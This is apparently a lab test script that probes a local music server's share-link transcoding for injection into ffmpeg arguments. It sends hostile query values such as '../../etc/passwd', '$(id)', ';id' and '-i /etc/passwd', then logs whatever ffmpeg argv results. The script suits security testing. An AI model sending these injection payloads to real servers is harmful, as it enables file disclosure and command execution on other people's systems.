import json, subprocess, time, os, glob, shutil, uuid

B = "http://127.0.0.1:4533"
LOG = "/tmp/ffmpeg-argv.log"
DATA = "/tmp/ndlab/data"

def curl(args, timeout=30):
    return subprocess.run(["curl", "-s", "-m", str(timeout)] + args, capture_output=True).stdout

TOK = json.loads(curl(["-X", "POST", B + "/auth/login", "-H", "Content-Type: application/json",
                       "-d", '{"username":"admin","password":"LabPass123!"}']))["token"]

def api(path, method="GET", body=None):
    a = ["-X", method, B + path, "-H", "x-nd-authorization: Bearer " + TOK]
    if body is not None:
        a += ["-H", "Content-Type: application/json", "-d", json.dumps(body)]
    return curl(a)

songs = json.loads(api("/api/song?_start=0&_end=20"))
FLAC = [s for s in songs if s["suffix"] == "flac"][0]["id"]

def clear_cache():
    for p in glob.glob(DATA + "/cache*"):
        shutil.rmtree(p, ignore_errors=True)
    for p in glob.glob(DATA + "/transcoding*"):
        shutil.rmtree(p, ignore_errors=True)

def make_share(fmt=None, bitrate=None):
    body = {"resourceIds": FLAC, "description": "lab-" + uuid.uuid4().hex[:6]}
    if fmt is not None: body["format"] = fmt
    if bitrate is not None: body["maxBitRate"] = bitrate
    r = api("/api/share", "POST", body)
    try:
        return json.loads(r)["id"]
    except Exception:
        print("   share create failed:", r[:200]); return None

def token_for(share_id):
    m3u = curl([B + "/share/" + share_id + "/m3u"]).decode()
    for line in m3u.splitlines():
        if "/share/s/" in line:
            return line.strip().rsplit("/", 1)[-1]
    return None

def read_log():
    try: return open(LOG, "rb").read().decode("utf-8", "replace")
    except FileNotFoundError: return ""

def req(label, fmt, bitrate, query):
    sid = make_share(fmt, bitrate)
    if not sid: return
    tok = token_for(sid)
    if not tok: print("### " + label, "-> NO TOKEN"); return
    clear_cache()
    open(LOG, "w").close()
    url = B + "/share/s/" + tok + ("?" + query if query else "")
    out = curl(["-o", "/tmp/out.bin", "-w", "%{http_code} %{size_download}", url], 40)
    time.sleep(1.0)
    log = read_log()
    print("### " + label)
    print("   signed: format=%r bitrate=%r   query=%r" % (fmt, bitrate, query))
    print("   HTTP:", out.decode())
    argv = log.replace("\x00", " ").strip()
    print("   ARGV:", argv if argv else "(no ffmpeg invocation)")
    print()

print("signed-format shares (fixed by share config), varying attacker query:\n")
req("baseline mp3/64", "mp3", 64, "")
req("format=mp3", "mp3", 70, "format=mp3")
req("format=../../etc/passwd", "mp3", 71, "format=../../etc/passwd")
req("format=$(id)", "mp3", 72, "format=$(id)")
req("format=;id", "mp3", 73, "format=;id")
req("maxBitRate=1", "mp3", 74, "maxBitRate=1")
req("timeOffset=-5", "mp3", 75, "timeOffset=-5")
req("timeOffset=999999", "mp3", 76, "timeOffset=999999")
req("offset/-ss injection", "mp3", 77, "-ss=1&offset=1&start=1")
req("sampleRate/channels", "mp3", 78, "sampleRate=1&channels=1")
req("combined", "mp3", 79, "maxBitRate=1&format=flac&timeOffset=3&bitrate=2&offset=4&sampleRate=1")
req("random keys", "mp3", 80, "a=-i%20/etc/passwd&b=%2Ftmp%2Fx&-i=/etc/passwd&x=--help")

print("\nadmin-configured hostile format (control: proves injection point exists or not):\n")
req("format=../../etc/passwd (admin)", "../../etc/passwd", 1, "")
req("format=mp3 -i /etc/passwd (admin)", "mp3 -i /etc/passwd", 81, "")
req("format=mp3$(id) (admin)", "mp3$(id)", 82, "")
